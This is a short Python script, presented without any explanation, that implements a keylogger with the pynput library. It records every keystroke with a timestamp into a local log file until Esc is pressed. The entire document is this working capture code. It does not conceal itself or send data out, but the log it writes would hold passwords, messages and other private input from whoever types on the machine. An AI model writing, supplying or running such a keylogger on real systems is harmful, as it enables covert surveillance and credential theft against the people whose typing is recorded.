from pynput import keyboard
import datetime

LOG_FILE = 'keystrokes.log'

def on_press(key):
    timestamp = datetime.datetime.now().strftime('%Y-%m-%d %H:%M:%S')
    try:
        char = key.char
    except AttributeError:
        char = f'[{key.name}]'
    with open(LOG_FILE, 'a') as f:
        f.write(f'{timestamp}  {char}\n')

def on_release(key):
    # Kill switch: Stop listener when 'Esc' is pressed
    if key == keyboard.Key.esc:
        return False

with keyboard.Listener(
    on_press=on_press,
    on_release=on_release
) as listener:
    listener.join()